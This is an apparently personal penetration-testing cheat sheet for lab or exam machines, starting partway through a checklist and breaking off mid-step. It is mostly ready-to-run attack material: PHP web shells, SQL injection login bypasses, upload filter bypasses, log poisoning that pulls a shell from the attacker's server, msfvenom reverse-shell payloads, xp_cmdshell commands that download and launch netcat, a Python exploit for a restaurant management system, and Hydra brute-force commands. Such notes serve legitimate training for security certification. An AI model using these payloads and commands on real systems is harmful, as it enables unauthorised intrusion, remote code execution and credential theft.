20. [ ] if a website has login use default credentials first `admin:admin` / `admin:password` ; or search for the default credentials of that web app online
21. [ ] view page source code for any `vhost` or any hint
22. [ ] search for version exploit 
23. [ ] sql injection 
24. [ ] ftp anonymous login ; leaked usernames via PDF metadata (exiftool)
25. [ ] smb anonymous login
26. [ ] redis
27. [ ] ident
28. [ ] ssh login , same password as username
29. [ ] ssh brute force
30. [ ] if you find any files like `.zip` on the website , download it and see the files, what content it has
31. [ ] magic bytes : file upload bypass

#### ==🔴Methodology (other): ==

try every cred you find everywhere, password reuse shows up a lot

1. Enumerate
- Nmap → ports, services, versions
- Check ftp anonymous/ smb nullguest for smb, default creds, configs/files, users
- Credential finding locations : landing page, every shown pages, directory,  look for names, username, password , weird string could be a username or password , name, email, street name, description, file
- Can't find password ? try username as password. spray this credentials to other service
- Reuse every credential everywhere : login page If you found

2. Web
- see : index.html ; 
- WhatWeb → tech + versions → `"version CVE"` (if doesnt work the first time then it doesnt work)
- Browse pages, source, comments, JS, files
- Hunt creds: names, emails, descriptions, `.git` + history
- Gobuster + SecLists → dirs/files : then sub directory again
- Check subdomains

3. Identify
- Public/CMS → CVE → WPScan / JoomScan / Nikto
- Custom → test functionality

4. Common Vectors
- SQLi → Boolean / UNION (add an extra - at the end of SQLi for it to work sometimes)
- File upload → extension/header/.htaccess bypasses (if its apache you can try uploading .htaccess)
- LFI / RFI
- Path Traversal
- Log Poisoning
- Command Injection

5. Exploit + Chain
- Validate CVE → exploit
- LFI + upload → code execution
- `.git` → source/secrets → creds
- Creds → other services
- Upload + misconfig → code execution
#### ==🔵Port Scanning : ==

==🔴If you find the number of ports less os suspicious that some ports are missing , revert the machine and try again==
==🔴ALWAYS RUN TWICE TO CONFIRM==

==🔵Nmap (TCP and UDP both)==
TCP :
```
sudo nmap --min-rate 10000 -sCV -p- -Pn <IP>
```
UDP :
```
sudo nmap -sU -p 161 -sV 192.168.183.156
OR
sudo nmap -F -sU -sV 192.168.158.149
OR
nmap -sU --top-ports 200 -T4 <IP>
```

Enumerate ==🔵SNMP== service on UDP port 161 :
```
snmp-check 192.168.120.94
```
under `Processes:` see the `Name` (specially) and `Path` for anything suspicious ; search on searchsploit

If you have a subnet and want to know how many hosts are there :
see the subnet first :
```
ip route
```
then : 
```
nmap -sn 192.168.100.0/24
```

## ==🟢Web Application (don't go by port number, look for http) ==

==🔴FOR ANYWEBSITE NAME , SEARCH THE WEBSITE NAME UP ON EXPLOIT DB/GOOGLE FOR EXPLOIT==

==🔴IF YOU DON'T GET REVERSE SHELL BACK , USE ONLY THAT PORT FOR LISTENER WHICH IS OPEN ON THE WEB SEVER OF THE IP==

COPY THE FULL PHP SHELL AND PASTE IT IN A `.php` FILE
DON'T DOWNLOAD DIRECLTY AND UPLOAD
##### ==🔵add to /etc/hosts==

when we enter an ip in the broswer and it loads for a long time and then gives and error
and on bottom left/right browser says : "looking up <domain.name>"

then add that to 
```
sudo nano /etc/hosts
```

add line :
```
<ip address>  <domain.name>
```

##### ==🔵Directory brute forcing : ==

==🔴RUN AGAINST ALL PORTS RUNNING HTTP
FOCUS ON THE STATUS CODE AND NOT JUST THE LINK WHICH IT GIVES ON THE RIGHT

==🟡THEN AGAIN DO RECURSIVE DIRECTORY BRUTE FORCING ON INTERESTING DIRECTORIES==

Quick initial scan : 
```
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 50 -u <IP>
```
PHP website with more thorough enumeration : 
```
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -x html,txt,php -u <IP>
```
==🔴After you find a directory then recursively brute force that sub-directory again
then check those also==

DO BOTH : 
If found nothing , then try bigger wordlist :
```
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

==🔴If IT IS ON A SPECIFIC PORT :==
```
sudo gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 50 -u http://10.48.176.186:49663
```

##### ==🔵Default Credentials : ==

of username : password same you found , 
admin:admin etc

phpmyadmin : 
username : root 
password : leave empty (in some versions it's "password")

##### ==🔵Check if virtual hosting is present : ==

website may be configured to respond to that hostname, not just the IP address.
the same IP can serve different websites based on the HTTP `Host` header.

Find other domain names you can find on the website 
for ex. in emails `<sample>@<sample>.<sample>`

Open a terminal and run:
```
sudo nano /etc/hosts
```
Go to the bottom and add all the other domain names:
```
<IP> mafialive.thm
```

##### ==🔵Virtual hosting Brute forcing : ==

add that to 
```
sudo nano /etc/hosts
```

add line :
```
<ip address>  <domain.name>
```

fuzz :
```
ffuf -c -u 'http://flight.htb' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H 'Host: FUZZ.flight.htb'
```

ADD FILTER TO REMOVE NOISE :
```
-fs <value> : filter size : remove all results whose size is <value>
-fw <value> : remove all results with word count as <value>
```

We have discovered a new vhost called `school` . Let's add this new entry to our `/etc/hosts` file.
```
echo "10.129.42.88 school.flight.htb" | sudo tee -a /etc/hosts
```
Let's visit the new vhost.

##### ==🔵Default files on the website : ==

robots.txt
```
curl -s http://mafialive.thm/robots.txt
```

whatever the file lists , go to that directory

```
/robots.txt
/about.html
```

##### ==🔵Use wappalyzer/whatweb : ==

use the wappalyzer extension to see the stack and its version 
and then check if that version's vulnerability is available or not

##### ==🔵SQL Injection :==

```
username : 'OR '' = ' 
password : leave empty
```

```
username:        admin' or '1'='1'#
password:        leave empty
```

```
username:      "'' OR 1=1-- '"
password:      "'' OR 1=1-- '"
```

##### ==🔵WordPress : ==

```
/wp-admin/
```

==🔵WordPress enumeration ==
```
wpscan --url http://192.168.143.105 -e ap,at, u, vp, vt
wpscan --url http://192.168.143.105 -e ap,at, u, vp, vt --api-token <API TOKEN>
```
==🔴FOCUS ON `[+] Enumerating All Plugins (via Passive and Aggressive Methods)`
AND WHATEVER PLUGIN YOU GET , SEARCH FOR IT'S EXPLOIT==

```
searchsploit "Site Editor"
wordpress <plugin name> exploit #on goolge
```
remove the `-` hypens in between

If the plugin has a lfi see if it exposes a user's password hash and then crack it

IN THE EXPLOIT CAREFULLY SEE WHAT IS IT ASKING FOR 
CHECK THE PAYLOAD SECTION IN THE EXPLOIT 
AND IF IT NEEDS A LISTENER OR NOT , (ON SAME PORT AS HTTP ONES OPEN ON THE MACHINE)

==🔵go to WordPress login page :==
```
http://10.3.3.34:9999/wordpress/wp-admin/
or
/wp-login.php
```

==🔵Brute force on WordPress login page :==
```
wpscan --url http://10.3.3.34:9999 -U userlist.txt --passwords /usr/share/wordlists/rockyou.txt
```
If only use username as `admin` :
```
echo admin > userlist.txt
```

==🔵After you login to WordPress as admin :==

Go to appearance > editor (on left)
Select theme to edit: Twenty Seventeen (on right) > click select on right to it
Select "Theme File" > 404 Template

now completely replace the contents of 
Twenty Seventeen: 404 Template (404.php)
with :
```
<?php system($_GET['cmd']); ?>
OR
<?=`$_GET[0]`?>
```
click update file in bottom

Now from the main url (NOT THE CURRENT URL):
then in a browser visit :
```
http://TARGET-IP/shenzi/wp-content/themes/THEME/404.php?cmd=whoami
# will execute `whoami`
OR
http://10.49.158.13/wordpress/wp-content/themes/twentyseventeen/404.php?0=id
```
it should execute command : `id`

now 
go to https://www.revshells.com/
make a reverse shell of `Python3 #1`
go to any online url encoder and encode it 
copy the new url encoded reverse shell
start listener :
```
rlwrap -cAr nc -lvnp 4444
```
then in the same browser tab visit :
```
http://10.49.158.13/wordpress/wp-content/themes/twentyseventeen/404.php?0=id

#REPLACE THE `id` with your url encoded reverse shell
```
you will get  a reverse shell back

When you get reverse shell of the web server, make sure to check out:
```
/var/www/html/wordpress/wp-config.php
```
There's often database credentials in there

==🔵Others :==

http-post-form brute with hydra:
```
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.11.1.251 https-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:S=Location" -V -e nsr -f -t 50
```

Proxychains:
```
proxychains -q wpscan --url http://10.3.3.34:9999 -e v,tt,u,ap
```

Find usernames:
```
https://<IP>/wp-json/wp/v2/users
wp-sitemap-users-1.xml
```

##### ==🔵If you got database credentials :==

check for password reuse for any password you find 
try 
```
su <username of the db/usernames on the machine>
```
and enter the same database password

try the database credentials you found against the local MariaDB/MySQL service:
```
mysql -u wordpress -pwordpress123 -D wordpress
```

```
show database 
use gallery_db
show tables
SELECT * FROM users;
```

If you get a MySQL prompt, run:
```
SHOW TABLES;
```
Run:
```
SELECT ID, user_login, user_pass FROM wp_users;
```
to exit
```
exit
```

##### ==🔵LFI (view= or page= in the URL): ==

==🔴Keep checking the URL bar if it's suspicious for LFI
`view=`
`page=`==
try to go one directory back one by one to see till where last it allows you

If the plugin has a lfi see if it exposes a user's password hash and then crack it

If the exploit is using URL Encoding , use cyber chef to decode it to understand the path
###### ==🟢Discovery Method 1 : 

Download wordlist : 
[Payloads list](LFI%20payloads.txt)
```
wget https://raw.githubusercontent.com/emadshanab/LFI-Payload-List/refs/heads/master/LFI%20payloads.txt
```

then do path traversal brute force from that directory :
```
ffuf -u 'http://mafialive.thm/test.php?view=/var/www/html/development_testing/FUZZ' \
-w 'LFI payloads.txt' -t 50
```
ADD THESE FILTERS IN LAST OF COMMAND to remove noise : 
- `FUZZ` is replaced with each wordlist entry.
- `-fs 286` — Filter by response size: Hides responses whose body size is exactly 286 bytes.    
- `-fw 41,<value>,<value>` — Filter by word count: Hides responses containing exactly 41 words.
- `-fl 16` — Filter by lines count: Hides responses containing exactly 16 lines.

Now in browser , try : 
Passwd : 
```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//..///etc/passwd
```
If it works , now look for log files replacing the last file in path : 
```
/var/log/apache2/access.log
/var/log/apache2/error.log  
/var/log/nginx/access.log  
/var/log/nginx/error.log  
/proc/sys/environ
```
then test if the log file loads : 
TIP : Reset machine and start afresh if there's too many logs
```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//..///var/log/apache2/access.log  
```
see if it has the `Mozilla/5.0 ...` — the User-Agent header sent by the browser.

###### ==🟢Discovery Method 2 : 

Access the content of `test.php` using PHP wrappers. This allows us to view the script source, where we discovered another flag and a code vulnerability:
```
test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php
```
so in url bar we have :
replace the parameters of `view=` or the `test.php` carefully
```
http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php
```

Decode the base64 code ; or use cyberchef to see what encoding is there
```
echo “<code_from_the_page>” | base64 -d
```

Understand the code : 

Condition A: Block a particular traversal string
```
!containsStr($_GET['view'], '../..')
```
The `!` means NOT. This condition passes only if the parameter does not contain the literal substring `../..`

The `&&` operator means both conditions must be true.

Condition B: Require a specific directory string
```
containsStr(
    $_GET['view'],
    '/var/www/html/development_testing'
)
```
The parameter must contain the specified directory path somewhere in the string.

Work-around :
The filter only blocks paths containing "**../..**" but allows other traversal sequences like "**..//..//**", and it only checks if the path contains the string "**/var/www/html/development_testing**", which can be bypassed by cleverly crafting the path to include that substring along with traversal sequences.
With this knowledge, attempt once again to read the **"/etc/passwd"** file

###### ==🟢Log poisoning :== 

now go to https://www.revshells.com/ to make revere shell of php pentest monkey
copy and paste in 
```
nano shell.php
```
start listener in another terminal
```
rlwrap -cAr nc -lvnp 4444
```
start python server in another terminal :
```
python -m http.server 80
```

inject a full PHP web shell by poisoning the Apache access log. Using **curl**, we sent a request to the target server with a malicious **User-Agent** header that would attempt to download and write a web shell from our controlled server:
```
curl -s http://mafialive.thm -A "<?php file_put_contents('shell.php', file_get_contents('http://<YOUR_MACHINE_IP>/shell.php'))?>"
```

now read the log file again in browser
refresh the log file page
```
http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//..///var/log/apache2/access.log  
```
now in browser access the shell to execute it :
```
http://mafialive.thm/shell.php
```

we get reverse shell back
now stabalise the shell :
enter 1 by 1
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo
fg
export TERM=xterm
```

###### ==🟢Get SSH Key :== 

Read this file
```
C:/Users/<username>/.ssh/id_rsa
```

Copy to a file : 
```
nano id_rsa
```

Save the recovered key locally and secure its permissions:
```
chmod 600 id_rsa
```

Connect :
```
ssh -i id_rsa <username>@<IP>
```

##### ==🔵RFI (remote file exclusion): ==

POC  :  
```
site.com/image.php?img= [ PAYLOAD ]
```

starting a `Python SimpleHTTPServer` on our attacking machine and try to browse to a test.txt file which contains the contents 'hello'.
```
python3 -m http.server 80
nano test.txt
# paste text : hello
```

```
http://192.168.230.58/image.php?img=http://<KALI IP>/test.txt
```

As this has worked for us and we know the target is running PHP we can attempt a PHP reverse shell. I set a PHP Reverse shell to listen in on port 4444 then browsed to it at:
```
http://192.168.230.58/image.php?img=http://<KALI IP>/phpshell.php
```
Which resulted in a shell.

IF WE DONT GET A SHELL ON THE LISTENER , USE A PORT IN PAYLOAD AND LISTENER WHICH MATCHES THAT OF ONE OF THE PORTS OPEN ON THE VICTIM MACHINE 
PREFRABLY ONE OF WEB SERVERS ONE , EX. SAMBA (445)

##### ==🔵CMS : ==

go to Exploit DB and search for CMS name [Link](https://www.exploit-db.com/)
if you have the version name , the better 

see the exploit code , what directory and option in the website it is going to 

To download the exploit to current directory : 
```
searchsploit -m Path
```

Priority : 
1. Arbitrary File Upload
###### ==🔵Drupal ==

search for `drupal version exploit github`
```
curl -s http://192.168.100.52/drupal/CHANGELOG.txt | head -30
```


```
whatweb http://192.168.100.52/drupal/
```
get version and search on searchsploit


##### ==🔴File upload : ==

COPY THE FULL PHP SHELL AND PASTE IT IN A `.php` FILE
DON'T DOWNLOAD DIRECLTY from 'revshells' AND UPLOAD

==🔴AFTER UPLOADING FIND THE DIRECTORY WHERE IT IS BEING UPLOADED 
YOU HAVE TO GO THERE AND CLICK ON IT TO EXEUCTE IT==
you have to browse also to the file location 
```
http://192.168.142.16/shell.php
```
or file the folder where it is getting uploaded 
or if you uploaded a web shell : 
```
http://192.168.142.16/shell.php?cmd=id
```

If uploading a reverse shell remember to add 
```
#!/bin/bash
```
on top 
and in cmd to pull our reverse shell : 
```
./exploit.py http://192.168.141.38 'wget -O - 192.168.45.159/rev.sh | bash'
```
###### ==🟢WEB SHELL :==

```
gedit shell.php
```
paste either of these :
```
<?php system($_GET['cmd']); ?>

OR

<?php if(isset($_GET['cmd'])){ echo '<pre>'; $cmd = ($_GET['cmd']); system($cmd); echo '</pre>'; die; } ?>
OR
<?php if(isset($_GET['tago'])){ $cmd = ($_GET['tago']); system($cmd); die; } ?
OR
<?=`$ GET[0]`?>
```
go to the file location and test :
```
<full path till payload>?0=id
```

###### ==🟢Reverse Shell : ==

Go to https://www.revshells.com/

Use PHP Pentest monkey ; change ip and port
save as
```
nano shell.php
```
start listener on kali : 
```
rlwrap -cAr nc -lvnp 4444
```

###### ==🟢if `.php` is blocked==

When you go to the folder where the files are being uploaded , nothing is there

Try renaming to other allowed extensions like : `.php5`  `.phtml` `.pht` `.phar`
```
mv shell.php shell.php5
```
Repeat the process again and try to see if it bypasses the upload.

###### ==🟢If all `.php` extensions are blocked : ==

if there is an Apache web server with a potential file upload vulnerability, always try a `.htaccess` file
create a new `.htaccess` file
```
nano .htaccess
```
paste : 
```
AddType application/x-httpd-php .
```

###### ==🟢Uploading magic bytes  : ==

If the website code has : 

Reads the first two bytes of the uploaded file.
```
$magic=fread($F,2);
```
Searches for '4D5A' within the string $magicbytes. If '4D5A' is not found, strpos() will return false.  
```
if ( strpos($magicbytes, '4D5A') === false ) {
```
`4D5A` is the hexadecimal representation of:
```
MZ
```

How to do now : 
open the payload : 
```
gedit payload.sh
```
At the beginning of the file, add two uppercase A’s then save and close.
like this : 
```
AA #add this on top of file , before everything else
<?php
```
In hexadecimal this becomes 41. We can see this when we open the file again in a hex editor.
now open the payload in hexedit
```
hexedit payload.sh
```

currently it will be having something like this in starting top left : 
the `41 41` here is our `AA` which we added on top of your file
```
41 41 0A 3C 
```
We want to change this to match our whitelist
so we make it to 
```
4D 5A 0A 3C
```
If you look to the right in the hex editor, you can see that the ASCII value becomes ‘MZ’.
Press CTRL+X to close and save the file.
Now we should be able to upload or file

Now we will try to navigate to the file
```
http://ip/upload/shellname
```



##### ==🔵Brute Force web login pages==

Burp suite cluster bomb
captured the POST, right-click → Send to Intruder → Positions tab → mark username and password as attack positions → Attack type = Cluster Bomb → Payloads

---

open burp suite > proxy > intercept
you have to capture the `POST` request first to the login page after submitting dummy creds

```
hydra -l admin -P /usr/share/wordlists/rockyou.txt 172.17.0.2 -s 8080 http-post-form "<LOGIN FORM LINK>:<COMPLETE_POST_PARAMETERS>:F=<FAILURE_TEXT>"
```

for `<LOGIN FORM LINK>` : 
see the login form link from the burpsuite first line ex. `POST /j_acegi_security_check HTTP/1.1`
so it will be `/j_acegi_security_check` 
also , if the login form link has the login page in a subdomain ex. `http://10.10.10.10/login` then the `/login` from here will get pre-pended to the `<LOGIN FORM LINK>`
so `/j_acegi_security_check` will become `/login/j_acegi_security_check`

for `<COMPLETE_POST_PARAMETERS>`
From your burp suite post request , check the line in which the password is going
paste the whole line here
and around your password you entered , make it ^PASS^ and for username make it ^USER^ (if you want to brute force the username too)

for the `<FAILURE_TEXT>` :
enter any message you see on the website if you enter the wrong credentials
ex. `Login failed`
hydra will check for every entry if that string appears or not , put it in `<FAILURE_TEXT>`

For a single username : `-l admin`
for a list of usernames : `-L usernames.txt`

##### ==🔵If found : sql_backup :==

We can use ‘cat’ to inspect the backup file.
```
cat <file>.sql
```
search for usernames and its password hashes

Search for usernames/passwords
```
grep -inE 'user|pass|username|password' <file>.sql
```

Inspect SQL dump
```
less <file>.sql
```
##### ==🔵SQL Injection : ==

If website has executable SQL commands : 
Php get upload option to upload any file on website itself 
```
https://gist.github.com/BababaBlue
```
code :
```
SELECT 
"<?php echo \'<form action=\"\" method=\"post\" enctype=\"multipart/form-data\" name=\"uploader\" id=\"uploader\">\';echo \'<input type=\"file\" name=\"file\" size=\"50\"><input name=\"_upl\" type=\"submit\" id=\"_upl\" value=\"Upload\"></form>\'; if( $_POST[\'_upl\'] == \"Upload\" ) { if(@copy($_FILES[\'file\'][\'tmp_name\'], $_FILES[\'file\'][\'name\'])) { echo \'<b>Upload Done.<b><br><br>\'; }else { echo \'<b>Upload Failed.</b><br><br>\'; }}?>"
INTO OUTFILE 'C:/wamp/www/uploader.php';
```
after that , upload `PHP Ivan Sincek` revershell to the website

##### ==🔵`<url>`/.git : ==

Dump the exposed Git repository
Install Git Dumper if necessary :
```
pip install git-dumper
```
or `https://github.com/arthaud/git-dumper`

Dump the repository:
```
git-dumper http://bullybox.local/.git git
```
Navigate through the downloaded files:
```
cd git
```

Search for credentials:
```
grep -RniE 'password|username|admin|dbuser' .
```
Inspect the configuration:
```
cat bb-config.php
```
You can also inspect the Git history:
```
git log
```
This can reveal information that is no longer present in the latest source files.

------------
OR 

Search for credentials:
```
git diff-tree -p HEAD
```

Login to FTP and ssh, and we got local.txt
login to ftp as well and check for local flag

##### ==🔵RMS (Restaurant Management System) : ==

start a listener :
```
rlwrap -cAr nc -lvnp 4444
```

run exploit :
```
python3 script.py http://10.49.165.151
```
we get reverse shell back

SEE THE EXPLOIT CODE BELOW :
###### Exploit code :

Modify : 
1. LHOST = ''  
2. LPORT = ''  
3. RHOST = '' # Target IP  

Cross check the RPORT , FILENAME , UPLOAD_ENDPOINT also 

```
#!/usr/bin/env python3  
import requests  
  
LHOST = ''  
LPORT = ''  
RHOST = '' # Target IP  
  
# Hardcoded info  
RPORT = '12340'  
FILENAME = 'exploit.php'  
UPLOAD_ENDPOINT = '/rms/admin/foods-exec.php'  
RS_ENDPOINT = '/rms/images/{}'  
PAYLOAD = '''<?php  
$sock=fsockopen("{}",{});  
$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);  
?>'''  
  
def populate_payload(ip: str, port: str) -> str:  
return PAYLOAD.format(ip, port)  
  
def build_endpoint(host: str, port: str, endpoint: str) -> str:  
return f'http://{host}:{port}{endpoint}'  
  
def main() -> None:  
  
target = build_endpoint(RHOST, RPORT, UPLOAD_ENDPOINT)  
  
files= {  
'photo': ( FILENAME, populate_payload(LHOST, LPORT).encode(), 'text/html' ),  
'submit': 'Add'  
}  
  
# Post payload  
requests.post(target, allow_redirects=False, files=files)  
  
# Go to reverse shell  
requests.get(build_endpoint(RHOST, RPORT, RS_ENDPOINT.format(FILENAME)))  
  
if __name__ == '__main__':  
main()
```


## ==🟢Services : ==

#### ==🔵SNMP (UDP port 161)==

The `snmpwalk` tool fails to enumerate the SNMPv1 service, requiring the use of `snmpbulkwalk` with version 2c specification:
```
snmpbulkwalk -c public -v2c <IP> .
```
This reveals two usernames embedded in the SNMP MIB tree: `john` and `kiero`.

FTP Access and SSH Key Retrieval :
Using the discovered usernames, Hydra performs credential reuse attacks against both FTP and SSH services:
```
hydra -L usernames.txt -P usernames.txt ftp://<IP>
```

This identifies the credential pair `kiero:kiero` for FTP access. FTP enumeration reveals an `id_rsa` private key file without password protection. The key is retrieved and used for SSH authentication:
```
chmod 600 id_rsa
ssh -i id_rsa john@192.168.158.149
```

-------

**Enumerate SNMP using the public community string**
```
snmpwalk -c public -v1 -t 10 192.168.183.156
```
The output disclosed system information:
```
iso.3.6.1.2.1.1.4.0 = STRING: "Me <Jack@oscp>"
iso.3.6.1.2.1.1.5.0 = STRING: "oscp.exam"
```
This revealed a potential username, `Jack`, and information about the machine.

**Enumerate SNMPv2c extensions**
```
snmpwalk -c public -v2c -t 10 192.168.183.156
```

Here, the configuration revealed:
```
/bin/sh -c "echo \"jack:3PUKsX98BMupBiCf\" | chpasswd"
```

Breaking that down:
- `echo "jack:password"` produces a username-password pair.

The credentials extracted were:
```
Username: jack
Password: 3PUKsX98BMupBiCf
```
You tested SSH:
```
ssh jack@<IP>
```
You also tested FTP:
```
ftp <IP>
```
And MySQL:
```
mysql -u jack -p'3PUKsX98BMupBiCf' -h <IP> -P 3306
```
The recorded authentication attempts did not succeed.

Enumerate the web services
Your scan identified several HTTP services, including port 8083.
You configured hostname resolution:
```
sudo nano /etc/hosts
```
Added:
```
<IP> oscp.example.com
<IP> oscp.exam
```
You discovered Vesta Control Panel running on:
```
https://<IP>:8083/
```
Identify the Vesta vulnerability
You searched for relevant exploits:
```
searchsploit Vesta
```
You then used the Vesta exploit script from your notes.

#### ==🔵SSH (Port 22)==

If you found that ssh is open 
and you find any username 

==🔴login in to the user on ssh 
and in password enter the username itself==

if ssh is open on another port : 
```
-p43022
```

ssh login : 
```
ssh username@ip
```
then enter password 

if you connect to ssh and are unable to execute any command , you are in a ==🔴restricted shell ==
to get out of it : 
https://www.hackingarticles.in/multiple-methods-to-bypass-restricted-shell/
go to `ed` editor , run : 
```
ed
```
Once we are in the ed-editor, we then run the following command to call /bin/sh:
```
! '/bin/sh'
```
After running the above command we can export a new path and then spawn a python shell then again export the path to have full functionover the shell session.
Run one by one : 
```
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin

python -c 'import pty; pty.spawn("/bin/bash")'

PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin
```

---

==🔴SSH brute-force==
```
hydra -l <username> -P <wordlist> ssh://192.168.100.52
```
or if you have a user list : 
```
sudo hydra -L user.txt -P /usr/share/wordlists/rockyou.txt -s 22 ssh://192.168.213.60
```

---

==🔴If you find a ssh key in format : ==
```
-----BEGIN RSA PRIVATE KEY-----
-----END RSA PRIVATE KEY-----
```
save in a file
```
nano id_rsa
```
give permissions
```
chmod 600 id_rsa 
```

connect : 
```
ssh adminuser@10.10.155.5 -i id_rsa
```

----

==🔴if it asks for a `passphrase` :==
```
Enter passphrase for key 'id_rsa': 
adminuser@10.10.155.5: Permission denied (publickey).
```

crack hash
```
ssh2john id_rsa > hash
```
run john : 
```
john hash -wordlist=/usr/share/wordlists/rockyou.txt
```
then with the cracked password , use it as `passphrase` and login again

#### ==🔵SMB (Port 139/445)==

==🔵List available shares :==
Anonymous SMB access
```
smbclient -L //10.48.176.186 -N
```


==🔵If a share appears , connect to it :==
```
smbclient //10.48.143.229/<share name> -N
```
If the connection succeeds, enter:
```
ls
```
to get all files :
```
mget *
# then enter "y"
```
Download the file :
```
get passwords.txt
```
then read the file on your kali folder

use cyberchef magic to decode it
If the password is in base 64 , decode it line by line using :
```
echo "<encoded string>" | base64 -d
```

#### ==🔵aspnet_client (.aspx) (Port 49663 : Microsoft IIS httpd)==

==🔵List available shares :==
Anonymous SMB access
```
smbclient -L //10.48.176.186 -N
```

==🔵If a share appears , connect to it :==
```
smbclient //10.48.143.229/<share name> -N
```
If the connection succeeds, enter:
```
ls
```
Download the file :
```
get passwords.txt
```
then read the file on your kali folder

use cyberchef magic to decode it
If the password is in base 64 , decode it line by line using :
```
echo "<encoded string>" | base64 -d
```

==🔵check to see if the share is linked to the webserver by trying to access the passwords.txt file that is in the share==
go to the website and check if it loads :
```
http://10.48.176.186/nt4wrksv/passwords.txt
```

==🔵Test Anonymous write access :==
make a demo file 
```
echo "SMB write test" > write-test.txt
```
again connect to the smb client 
```
smbclient //10.48.176.186/nt4wrksv -N
```
upload file : 
```
put write-test.txt
```
check :
```
ls
```
go to the website and check if it loads :
```
http://10.48.176.186/nt4wrksv/write-test.txt
```

==🔵Exploitation==
now make a reverse shell 
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.142.71 LPORT=4444 -f aspx -o pwn.aspx
```
start listener
```
rlwrap -cAr nc -lvnp 4444
```

now upload the reverse shell to the smb share :
again connect to the smb client 
```
smbclient //10.48.180.94/nt4wrksv -N
```
upload file : 
```
put pwn.aspx
```

now execute the file :
```
curl -i http://10.48.180.94:49663/nt4wrksv/pwn.aspx
```
we get reverse shell back on our listener

#### ==🔵NFS (Port 2049) :==

```
apt install nfs-common
```

show you available shares (example /home)
```
showmount -e 10.48.163.68
```

make a new folder
```
sudo mkdir /mnt/new_back
```

mount the available NFS folder to our made folder:
```
sudo mount -t nfs 10.48.163.68:/users /mnt/new_back -o nolock
```

see the contents of the folder mounted :
```
sudo ls -la /mnt/new_back
```

#### ==🔵FTP (port 21)==

Try FTP Credential Spraying
If you get any password, reconnect to ftp with new username and password 
and try ssh logins also

---

Connect to the ftp server : (OPTIONAL - SKIP THIS STEP)
```
nc -nvv <VICTIM IP> 21
```

Connect:
```
ftp 10.129.47.240
```
When prompted:
```
Name: anonymous
Password: anonymous
```
Then enumerate everything:
```
ls -la
```

----

confirm FTP is writable
On your FTP session:
```
put test.txt
```
If it says:
```
226 Transfer complete
```
then the directory is writable.

Use MSFvenom to generate the aspx payload.
```
msfvenom -p windows/shell_reverse_tcp -f aspx LHOST=10.10.14.138 LPORT=4444 -o reverse-shell.aspx
```
Then, we’ll upload the generated payload on the FTP server and confirm that it has been uploaded.
```
put reverse-shell.aspx
```
check 
```
ls 
```

Start listener on kali
```
nc -nlvp 4444
```

In the web browser load the **reverse-shell.aspx** file we uploaded in the FTP server.
```
http://10.129.47.240/reverse-shell.aspx
```
Go back to your listener to see if the shell connected back.

-------

Extract metadata using ExifTool
Back in your Kali terminal:
```
exiftool -a -u BROCHURE-TEMPLATE.pdf
# similarly for all pdf's
```
The metadata revealed:
```
Username : Password
```
These names provided potential usernames for further enumeration.

Can use it for login panels , 

#### ==🔴If you found database credentials :==

Browsing `/var/www/html` shows a db.php file. Reading the contents of this provides us with login information for MySQL.

connect to it from inside the machine shell only :
```
mysql -u <username> -p 
```
it will prompt for password

enumerate :
```
show databases;
use <database name>
show tables;
select * from <table name>
```
you can now repeat these commands over again

CHECK FOR PASSWORD RESUE FROM THE DATABASE PASSWORD YOU FOUND FOR OTHER USERS
```
sudo su
```
check if it's the same password for user root as well or any other user as well

#### ==🔵MSSQL (port 1443) :==

##### ==🔴For AD only :==

==🔴CONNECT FOR AD : ==
Connect remotely to MSSQL instance with Windows authentication
```
impacket-mssqlclient sql_svc:<password>@10.10.118.148 -windows-auth
```
You should see something similar to:
```
SQL>
```
If DNS resolution is not working, make sure the domain and domain controller names resolve through `/etc/hosts`, based on your scan results.

---

==🔴FOR AD : ==
Enable advanced SQL Server options
```
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
```
Enable `xp_cmdshell`
```
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Set up the file transfer
On Kali, navigate to the folder containing `nc.exe`:
```
download netcat in the downloads folder
```
Start a Python HTTP server:
```
python3 -m http.server 1234
```
Return to your MSSQL client.
Execute:
```
EXECUTE xp_cmdshell 'powershell wget http://10.10.118.147:1234/nc.exe -outfile C:\Users\Public\nc.exe';
```

Start the Netcat listener
On Kali, open another terminal:
```
rlwrap nc -lvnp 4444
```

Execute the reverse shell on MS02
Back in the MSSQL client:
```
EXECUTE xp_cmdshell 'C:\Users\Public\nc.exe -e powershell 10.10.118.147 4444';
```

Once the connection arrives, execute:
```
whoami
```

##### ==🔴Connect ==

Use Impacket's MSSQL client with the credentials :
```
impacket-mssqlclient '<DOMAIN NAME>/<USERNAME>:<PASSWORD>@<FQ DOMAIN NAME>'
```

##### ==🔴xp_cmdshell ==

enable `xp_cmdshell`
```
enable_xp_cmdshell
```

start listener :
```
rlwrap -cAr nc -lvnp 4444
```

I’ll grab a PowerShell #3 (Base64) reverse shell from [revshells.com](https://www.revshells.com/), and run it with `xp_cmdshell`:
```
